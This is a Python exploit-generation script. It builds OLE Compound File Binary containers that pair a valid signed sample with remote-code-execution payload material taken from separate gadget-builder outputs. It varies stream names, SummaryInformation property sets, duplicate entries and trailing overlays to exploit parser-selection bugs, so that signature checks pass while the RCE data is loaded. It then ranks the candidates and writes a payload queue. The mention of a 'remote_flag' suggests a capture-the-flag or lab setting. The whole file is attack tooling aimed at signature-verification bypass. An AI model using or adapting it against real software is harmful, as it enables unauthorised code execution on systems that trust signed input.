#!/usr/bin/env python3
"""Build a compact queue for OLE Compound File Binary parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-ole-cfb-payloads"
SECTOR = 512

FREESECT = 0xFFFFFFFF
ENDOFCHAIN = 0xFFFFFFFE
FATSECT = 0xFFFFFFFD
NOSTREAM = 0xFFFFFFFF

FMTID_SUMMARY = bytes.fromhex("e0859ff2f94f6810ab9108002b27b3d9")
FMTID_DOCSUMMARY = bytes.fromhex("02d5cdd59c2e1b10939708002b2cf9ae")


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def align_up(value: int, align: int) -> int:
    return (value + align - 1) // align * align


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown OLE value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


def pad4(data: bytes) -> bytes:
    return data + b"\x00" * ((4 - len(data) % 4) % 4)


def property_set_lpstr(texts: list[bytes], fmtid: bytes) -> bytes:
    values = []
    for idx, text in enumerate(texts):
        encoded = text.replace(b"\x00", b"\n") + b"\x00"
        values.append((2 + idx, struct.pack("<II", 0x1E, len(encoded)) + pad4(encoded)))
    prop_table_size = 8 + len(values) * 8
    offset = prop_table_size
    entries = bytearray()
    body = bytearray()
    for prop_id, value in values:
        entries.extend(struct.pack("<II", prop_id, offset))
        body.extend(value)
        offset += len(value)
    prop_set = struct.pack("<II", prop_table_size + len(body), len(values)) + bytes(entries) + bytes(body)
    return struct.pack("<HHI16sI", 0xFFFE, 0, 0, b"\x00" * 16, 1) + fmtid + struct.pack("<I", 48) + prop_set


def directory_entry(name: str, obj_type: int, child: int, start_sector: int, size: int, right: int = NOSTREAM) -> bytes:
    encoded = name.encode("utf-16le") + b"\x00\x00"
    if len(encoded) > 64:
        raise ValueError(f"OLE directory name too long: {name!r}")
    data = bytearray(128)
    data[0 : len(encoded)] = encoded
    struct.pack_into("<H", data, 64, len(encoded))
    data[66] = obj_type
    data[67] = 1
    struct.pack_into("<III", data, 68, NOSTREAM, right, child)
    data[80:96] = b"\x00" * 16
    struct.pack_into("<I", data, 96, 0)
    struct.pack_into("<QQ", data, 100, 0, 0)
    struct.pack_into("<I", data, 116, start_sector)
    struct.pack_into("<Q", data, 120, size)
    return bytes(data)


def ole_file(streams: list[tuple[str, bytes]], overlay: bytes = b"") -> bytes:
    if len(streams) > 3:
        raise ValueError("minimal CFB builder supports at most three stream entries")
    sectors: list[bytes] = []
    fat_entries: list[int] = []

    def add_sector(data: bytes) -> int:
        sector_id = len(sectors)
        sectors.append(data.ljust(SECTOR, b"\x00")[:SECTOR])
        fat_entries.append(ENDOFCHAIN)
        return sector_id

    fat_sector_id = add_sector(b"")
    dir_sector_id = add_sector(b"")
    stream_meta: list[tuple[str, int, int, list[int]]] = []
    for name, content in streams:
        padded_len = max(SECTOR, align_up(len(content), SECTOR))
        chunk_ids: list[int] = []
        for off in range(0, padded_len, SECTOR):
            chunk_ids.append(add_sector(content[off : off + SECTOR]))
        for idx, sector_id in enumerate(chunk_ids):
            fat_entries[sector_id] = chunk_ids[idx + 1] if idx + 1 < len(chunk_ids) else ENDOFCHAIN
        stream_meta.append((name, chunk_ids[0], len(content), chunk_ids))

    fat_entries[fat_sector_id] = FATSECT
    fat_entries[dir_sector_id] = ENDOFCHAIN
    while len(fat_entries) < 128:
        fat_entries.append(FREESECT)
    sectors[fat_sector_id] = struct.pack("<128I", *fat_entries[:128])

    entries = [directory_entry("Root Entry", 5, 1 if stream_meta else NOSTREAM, ENDOFCHAIN, 0)]
    for idx, (name, start, size, _chain) in enumerate(stream_meta, start=1):
        right = idx + 1 if idx < len(stream_meta) else NOSTREAM
        entries.append(directory_entry(name, 2, NOSTREAM, start, size, right))
    while len(entries) < 4:
        entries.append(b"\x00" * 128)
    sectors[dir_sector_id] = b"".join(entries[:4])

    difat = [fat_sector_id] + [FREESECT] * 108
    header = bytearray(SECTOR)
    header[0:8] = bytes.fromhex("d0cf11e0a1b11ae1")
    struct.pack_into("<H", header, 24, 0x003E)
    struct.pack_into("<H", header, 26, 0x0003)
    struct.pack_into("<H", header, 28, 0xFFFE)
    struct.pack_into("<H", header, 30, 9)
    struct.pack_into("<H", header, 32, 6)
    struct.pack_into("<I", header, 40, 0)
    struct.pack_into("<I", header, 44, 1)
    struct.pack_into("<I", header, 48, dir_sector_id)
    struct.pack_into("<I", header, 52, 0)
    struct.pack_into("<I", header, 56, 0)
    struct.pack_into("<I", header, 60, ENDOFCHAIN)
    struct.pack_into("<I", header, 64, 0)
    struct.pack_into("<I", header, 68, ENDOFCHAIN)
    struct.pack_into("<I", header, 72, 0)
    struct.pack_into("<109I", header, 76, *difat)
    return bytes(header) + b"".join(sectors) + overlay


def make_ole(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    texts = [fields_text(group, value_mode) for group in groups]
    if container_kind == "summary_property_streams":
        streams = [
            ("\x05SummaryInformation", property_set_lpstr(texts[:1] or [b""], FMTID_SUMMARY)),
            ("\x05DocumentSummaryInformation", property_set_lpstr(texts[1:] or texts[:1] or [b""], FMTID_DOCSUMMARY)),
        ]
        return ole_file(streams)
    if container_kind == "raw_summary_streams":
        streams = [
            ("\x05SummaryInformation", texts[0] if texts else b""),
            ("\x05DocumentSummaryInformation", b"\n".join(texts[1:] or texts[:1])),
        ]
        return ole_file(streams)
    if container_kind == "named_streams":
        streams = [(f"Save{idx}", text) for idx, text in enumerate(texts)]
        return ole_file(streams[:3])
    if container_kind == "duplicate_named_streams":
        streams = [("Save", text) for text in texts]
        return ole_file(streams[:3])
    if container_kind == "split_summary_named":
        streams = [
            ("\x05SummaryInformation", property_set_lpstr(texts[:1] or [b""], FMTID_SUMMARY)),
            ("Save", b"\n".join(texts[1:] or texts[:1])),
        ]
        return ole_file(streams)
    if container_kind == "trailing_blob":
        first = texts[:1] or [b""]
        rest = texts[1:] or texts[:1]
        return ole_file([("Save", first[0])], b"\n".join(rest))
    raise ValueError(f"unknown OLE container kind {container_kind}")


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"summary_property_streams", "raw_summary_streams", "duplicate_named_streams", "split_summary_named"}:
        value += 18
    if value_mode in {"lines", "nullsep"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 1400
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, make_ole(container_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = [
        "summary_property_streams",
        "raw_summary_streams",
        "named_streams",
        "duplicate_named_streams",
        "split_summary_named",
        "trailing_blob",
    ]
    value_modes = ["bare", "lines", "nullsep"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "ole_valid_then_rce_streams", fieldset, container_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "ole_rce_then_valid_streams", fieldset, container_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "ole_duplicate_fields_valid_then_rce", fieldset, container_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "ole_active_next_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest)], [("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "ole_index_one_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest)], [(payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "ole_full_inner_valid_then_rce_streams", "inner", container_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "ole_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "ole_full_inner_active_next", "inner", container_kind, value_mode, [[("CurrentInner", valid_inner)], [("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "ole_full_inner_index_one", "inner", container_kind, value_mode, [[("Inner0", valid_inner)], [("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_ole_cfb_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_ole_cfb",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in OLE CFB streams, SummaryInformation property sets, duplicate stream names, and overlays to target parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_ole_cfb_rank"] = idx
        rec["inner_ole_cfb_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
